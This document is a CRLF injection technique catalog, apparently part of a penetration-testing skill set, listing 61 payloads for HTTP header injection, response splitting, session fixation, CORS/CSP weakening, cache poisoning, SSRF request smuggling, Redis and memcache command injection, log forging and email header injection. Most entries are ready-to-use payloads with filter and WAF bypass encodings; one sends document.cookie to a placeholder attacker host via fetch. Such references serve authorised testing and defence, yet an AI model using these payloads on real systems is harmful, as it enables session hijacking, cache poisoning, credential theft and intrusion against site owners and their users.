# CRLF Technique Catalog (55+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§J. Foundation is PortSwigger / OWASP
CWE-93/113; advanced entries draw on HackTricks, PayloadsAllTheThings (CRLF),
and real bounty/CVE writeups. Replace noisy exfil/destructive actions with
scoped PoCs (benign marker header, `print()`, own-host callback) in client work.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 6 · §B 12 · §C 12 · §D 6 · §E 4 · §F 3 · §G 5 · §H 4 ·
> §I 4 · §J 5 = **61** distinct techniques. Enumerated as *line-break forms ×
> injected-header types × impact/sink contexts*. Pick by context (`02`) and
> delimiter survival (`05`).

---

## §A — Detection & confirmation primitives

**▸ A1. Marker-header injection probe ★.** The one probe that confirms header
injection with zero side effects. A new real header line = vulnerable.
```
?param=‹orig›%0d%0aX-Canary-zqxj9:%20pwn
```

**▸ A2. One-delimiter-at-a-time ladder.** Learn which break form the filter
passes before spending a full payload (detail in `05`).
```
%0d%0a   →   %0a   →   %0d   →   %250d%250a   →   %E5%98%8A%E5%98%8D
```

**▸ A3. Reflected-vs-encoded check.** Confirm the break is *raw*, not echoed as
literal `%0d%0a`. Read raw bytes; a literal `%0d%0a` in the header value = safe.
```
?x=A%0d%0aB     → header shows two lines (vuln) vs "A%0d%0aB" / "A B" (encoded/stripped)
```

**▸ A4. Double-write response-split probe.** Inject a full blank line; a status
line appearing *inside the body* = response splitting, not just header inject.
```
?x=1%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aFoo:bar
```

**▸ A5. Path-segment & non-param positions.** Many redirect sinks split only
from the path, not the query.
```
GET /redir/http://x%0d%0aX-Canary-zqxj9:1 HTTP/1.1
```

**▸ A6. Blind OOB confirmation.** For request-context/log/mail sinks with no
visible reflection — fire a callback you can observe.
```
‹value›%0d%0aX-Canary:%20http://‹ID›.oast.site/‹loc›     (watch collaborator)
```

---

## §B — Line-break delimiter & encoding variants

Each is the *same* injected header expressed with a different break form; use
whichever survives the filter/decoder (full detail + CVEs in `05`).

**▸ B1. Full CRLF ★.** The canonical terminator.
```
%0d%0aSet-Cookie:%20x=1
```

**▸ B2. Lone LF ★.** Many servers accept bare `\n`; often bypasses a `\r\n`-only
filter.
```
%0aSet-Cookie:%20x=1
```

**▸ B3. Lone CR.** Some parsers treat a bare `\r` as a line end (or as
whitespace that still splits a token).
```
%0dSet-Cookie:%20x=1
```

**▸ B4. Double URL-encoding.** When a proxy/WAF decodes once but the app decodes
again.
```
%250d%250a  →  (first decode) %0d%0a  →  (app decode) CRLF
```

**▸ B5. Unicode / UTF-8 "overlong-ish" stripping ★.** Firefox-style clients map
certain non-ASCII chars down to CR/LF when serializing; and some servers strip
the high byte leaving the ASCII low byte.
```
%E5%98%8A → LF   %E5%98%8D → CR   %E5%98%BC → '<'   %E5%98%BE → '>'
嘊嘍Set-Cookie:x=1    /    %E5%98%8A%E5%98%8DSet-Cookie:x=1
```

**▸ B6. Mixed/partial sequences.** `%0d%0d%0a`, `%0a%0d`, `%0d %0a` — defeat
naive exact-string `\r\n` blacklists.
```
%0d%0d%0aSet-Cookie:x=1     %0a%0dSet-Cookie:x=1
```

**▸ B7. Raw literal bytes (non-URL contexts).** In headers/JSON/body, send the
actual `0x0D 0x0A` bytes, not `%`-encoding.
```
Referer: val<CR><LF>X-Canary-zqxj9: 1
```

**▸ B8. Double-encoded unicode.** Stack B4 and B5 against two-layer decoders.
```
%25E5%259%98%258A…   (decode once → %E5%98%8A → LF)
```

**▸ B9. Null-byte / junk split of the keyword.** Break a WAF signature on
`Set-Cookie`/`Location` while the app still parses it.
```
%0d%0aSet-%00Cookie:x=1      %0d%0aLocat%09ion:https://‹host›
```

**▸ B10. Obsolete header folding (obs-fold).** Leading space/tab after a break
makes some intermediaries fold — evades per-line filters.
```
%0d%0a%09X-Injected:1        %0d%0a%20X-Injected:1
```

**▸ B11. `%23` fragment truncation trick.** A trailing `#` can cut the app's own
suffix so your injected break lands cleanly in `Location`.
```
?url=https://‹host›%0d%0aX-Canary:1%23
```

**▸ B12. Charset/`%u` and alternate encodings.** `%u000d%u000a` (IIS-style),
charset-confusion where the response charset is attacker-influenced (`05`).
```
%u000d%u000aSet-Cookie:x=1
```

---

## §C — Injected-header catalog (what to put after the break)

Each injected header is a distinct impact. Combine with any §B break form.

**▸ C1. Arbitrary custom header.** Proof-of-concept / downstream confusion.
```
%0d%0aX-Injected:%20pwned
```

**▸ C2. `Set-Cookie` injection ★.** Plant/overwrite a cookie → fixation (`E`).
```
%0d%0aSet-Cookie:%20sessionid=‹attacker-sid›;%20path=/
```

**▸ C3. `Location` injection ★.** Add/override redirect target → open redirect.
```
%0d%0aLocation:%20https://‹your-host›
```

**▸ C4. `Access-Control-Allow-Origin` injection ★.** Weaken CORS → cross-origin
data theft (`G`, `../cors`).
```
%0d%0aAccess-Control-Allow-Origin:%20*
%0d%0aAccess-Control-Allow-Origin:%20https://‹your-host›%0d%0aAccess-Control-Allow-Credentials:%20true
```

**▸ C5. `Content-Type` override ★.** Flip a JSON/text endpoint to `text/html`
so an injected body is rendered → XSS even without a full split.
```
%0d%0aContent-Type:%20text/html
```

**▸ C6. `Content-Length` / `Content-Length:0`.** Truncate the server's own body
so your injected body is what's displayed (`D`).
```
%0d%0aContent-Length:%200%0d%0a%0d%0a‹your body›
```

**▸ C7. `X-XSS-Protection:0` injection.** Disable the legacy auditor to let a
reflected XSS fire (legacy browsers / chained PoCs).
```
%0d%0aX-XSS-Protection:%200
```

**▸ C8. Cache-control family injection ★.** Force a response to be cached (or
not) → cache poisoning / deception (`H`, `../web-cache`).
```
%0d%0aCache-Control:%20public,%20max-age=99999
%0d%0aX-Cache-Control:%20...%0d%0aPragma:%20...
```

**▸ C9. `Refresh` / meta-ish redirect header.** Timed redirect even where
`Location` is sanitized separately.
```
%0d%0aRefresh:%200;url=https://‹your-host›
```

**▸ C10. `Link` / `Content-Security-Policy` injection.** Add a CSP (break a
page) or add a `Link: rel=preload` to your host; or inject a *second* CSP that a
browser unions to weaken, depending on parser (`G`).
```
%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'
```

**▸ C11. `Content-Disposition` injection.** Force a download / change filename
(mild, but useful for phishing / content confusion).
```
%0d%0aContent-Disposition:%20attachment;filename=invoice.html
```

**▸ C12. Authentication/cache-key headers (`Vary`, `WWW-Authenticate`).** Inject
`Vary` to manipulate cache keying, or `WWW-Authenticate: Basic` to pop a
credential prompt on the trusted origin (phishing).
```
%0d%0aWWW-Authenticate:%20Basic%20realm="Session%20expired,%20re-login"
%0d%0aVary:%20User-Agent
```

---

## §D — Response splitting & body control

**▸ D1. Header-block close + injected body ★.** `CRLFCRLF` ends headers; the
rest is your body. Works when the server emits no body of its own.
```
%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
```

**▸ D2. Content-Length truncation of server body.** Set `Content-Length:0` so
the real body is dropped and only your appended body renders (`C6`).
```
%0d%0aContent-Length:0%0d%0a%0d%0a<svg onload=print()>
```

**▸ D3. Full two-response split (proxy/cache era) ★.** Emit a complete second
response; a caching proxy stores it under the next request's key.
```
%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0aContent-Length:35%0d%0a%0d%0a<script>alert(document.domain)</script>
```

**▸ D4. Chunked-body smuggle.** Use chunked transfer to place an exact-size HTML
payload past filters that watch Content-Length.
```
%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg onload=alert(document.domain)>%0d%0a0%0d%0a
```

**▸ D5. Duplicate-header override.** Inject a *second* copy of a header the app
already sends; many parsers honor first-or-last, letting you override
`Location`/`Content-Type`/CSP.
```
%0d%0aContent-Type:text/html      (overrides the app's application/json on last-wins stacks)
```

**▸ D6. Partial-page / dangling injection.** When you can't fully split, inject
markup into a header that is later reflected into the body (combine with `../xss`
dangling-markup for token theft).
```
%0d%0aX-Foo:1</title><script>…    (only if the header is later echoed in body)
```

---

## §E — Cookie / session techniques

**▸ E1. Session fixation via `Set-Cookie` ★.** Force a known session id into the
victim; they authenticate into *your* session. (`04`, `06`)
```
%0d%0aSet-Cookie:%20SESSION=‹attacker-known›;%20Path=/;%20Domain=.‹target›
```

**▸ E2. Security-cookie overwrite.** Overwrite CSRF/consent/feature cookies to
disable a protection or flip a flag.
```
%0d%0aSet-Cookie:%20csrf=;%20Max-Age=0      (clear)   or set a known value
```

**▸ E3. Cookie scoping / domain pin.** Set a cookie on a parent domain to affect
sibling apps (cookie-tossing enabler).
```
%0d%0aSet-Cookie:%20pref=x;%20Domain=.‹parent-domain›;%20Path=/
```

**▸ E4. Cookie-bomb / DoS.** Inject many/oversized cookies so subsequent
requests exceed header limits (431) — self-contained DoS PoC.
```
%0d%0aSet-Cookie:%20a=‹4kb›%0d%0aSet-Cookie:%20b=‹4kb› …
```

---

## §F — Redirect / Location

**▸ F1. Open redirect via injected `Location` ★.** Add a `Location` where none
was intended, or override the app's.
```
%0d%0aLocation:%20https://‹your-host›%0d%0a%0d%0a
```
⚑ If only the break is filtered but the host value is still yours → it's a plain
open redirect; pivot to `../open-redirect`.

**▸ F2. Redirect + status forge.** Pair with a `Content-Length:0` split and a
`302` status so the browser follows cleanly.
```
%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 302 Found%0d%0aLocation:https://‹your-host›%0d%0a%0d%0a
```

**▸ F3. `Refresh`-header redirect.** Alternate redirect vector surviving a
`Location`-specific sanitizer (`C9`).
```
%0d%0aRefresh:0;url=https://‹your-host›
```

---

## §G — Security-header manipulation

**▸ G1. CORS ACAO + credentials ★.** Reflect your origin and allow credentials →
read authenticated responses cross-origin (`06`, `../cors`).
```
%0d%0aAccess-Control-Allow-Origin:%20https://‹your-host›%0d%0aAccess-Control-Allow-Credentials:%20true
```

**▸ G2. CSP strip / weaken ★.** Inject a permissive CSP (or a duplicate that a
browser treats as the effective one on some stacks) to enable inline JS.
```
%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'%20'unsafe-eval'
```

**▸ G3. HSTS / security-header removal by override.** Inject a weaker duplicate
of a security header the app sets (last/first-wins dependent).
```
%0d%0aStrict-Transport-Security:%20max-age=0
```

**▸ G4. `X-Frame-Options` / framebuster override.** Inject `ALLOWALL`/absent to
enable clickjacking of a normally-framebusted page (`../clickjacking`).
```
%0d%0aX-Frame-Options:%20ALLOWALL
```

**▸ G5. `X-XSS-Protection:0` + injected reflected XSS.** Disable the auditor and
supply the script in the same split (`C7`, `D4`).
```
%0d%0aX-XSS-Protection:0%0d%0aContent-Type:text/html%0d%0a%0d%0a<svg onload=alert(document.domain)>
```

---

## §H — Cache poisoning via injected headers

**▸ H1. Force-cache a split response ★.** Inject `Cache-Control: public` + a
long `max-age` so a shared cache stores your forged/split response for all users
(`06`, `../web-cache`).
```
%0d%0aCache-Control:%20public,max-age=31536000%0d%0a%0d%0a<script>…</script>
```

**▸ H2. Cache-key manipulation via `Vary`.** Inject/alter `Vary` to control how
the cache keys, widening who receives the poisoned entry.
```
%0d%0aVary:%20Origin
```

**▸ H3. Cache deception assist.** Combine CRLF Content-Type override with a
cacheable path so a cache stores a victim's authenticated page as a "static"
asset (`../web-cache`).
```
%0d%0aContent-Type:%20text/css        (on /account;.css-style path)
```

**▸ H4. Poison redirect in cache.** Cache a forged `Location` so every user of
the cached key is redirected to your host (combine F1+H1).
```
%0d%0aLocation:https://‹your-host›%0d%0aCache-Control:public,max-age=99999
```

---

## §I — Request-context (outbound) CRLF

For CR/LF that lands in a request the server builds (SSRF/smuggling adjacency).

**▸ I1. Outbound header injection ★.** Inject a header into the server's
outbound fetch (auth token, host override) toward an internal service.
```
http://internal/‹x›%0d%0aAuthorization:%20Bearer%20‹forged›
```

**▸ I2. Smuggled second request.** `CRLFCRLF` + a full request line to pivot to
an internal endpoint via the server's own client.
```
http://internal/%0d%0a%0d%0aGET%20/admin%20HTTP/1.1%0d%0aHost:internal%0d%0a%0d%0a
```

**▸ I3. H2→H1 downgrade CRLF (request splitting) ★.** Insert a real newline into
an HTTP/2 header value (Burp Inspector `Shift+Return`); the H1 back end splits.
Full treatment in `../request-smuggling`.
```
foo: bar<newline><newline>GET /admin HTTP/1.1<newline>Host: internal
```

**▸ I4. Library-level URL CRLF (CVE classes).** Abuse a vulnerable HTTP client
that doesn't reject CR/LF in the URL/host (Python urllib CVE-2019-9740/-9947, Go
net/http host CVE-2023-29406) to inject headers or a Redis command (`05`).
```
http://host:6379/%0d%0aSET%20key%20val%0d%0a      (urllib → Redis)
```

---

## §J — Non-HTTP sinks (log / mail / backend protocols)

**▸ J1. Log line forging ★.** Inject a fake log entry to frame a user or hide
activity.
```
admin%0d%0a[2026-01-01 00:00:00] INFO login ok user=victim ip=1.2.3.4
```

**▸ J2. Stored XSS in a log viewer.** Plant markup that a web log dashboard
renders (blind-XSS into SOC tooling).
```
"><svg onload=fetch('//‹your-host›/'+document.cookie)>   (in User-Agent/Referer)
```

**▸ J3. Email header injection ★.** Inject `Bcc`/extra recipients/headers via a
name/subject field (spam relay, spoof).
```
Name%0d%0aBcc:%20victim-list@‹x›%0d%0aContent-Type:text/html
```

**▸ J4. Memcache text-protocol injection.** CR/LF in a value serialized into a
memcached command injects a second command.
```
key%0d%0aset%20injected%200%200%204%0d%0apwnd%0d%0a
```

**▸ J5. Redis RESP / inline-command injection.** CR/LF in a value reaching Redis
(e.g. via SSRF+urllib) injects `SET`/`CONFIG` commands → persistence/RCE chains.
```
%0d%0aSET%20crackit%20"‹payload›"%0d%0aCONFIG%20SET%20dir%20/var/www%0d%0a
```

---

## Choosing fast

- Confirm first → §A (marker header), then read `04` for the matching impact.
- Break form blocked → §B, then `05-encoding-and-waf-bypass.md`.
- Want one high-impact header → §C/§E/§F/§G (cookie/redirect/CORS/CSP).
- Want body/XSS → §D + `../xss` and `06`.
- Want it to persist for all users → §H + `../web-cache`.
- CR/LF is in an outbound request → §I + `../ssrf` / `../request-smuggling`.
- No HTTP reflection (logs/mail/cache) → §J + `06`.
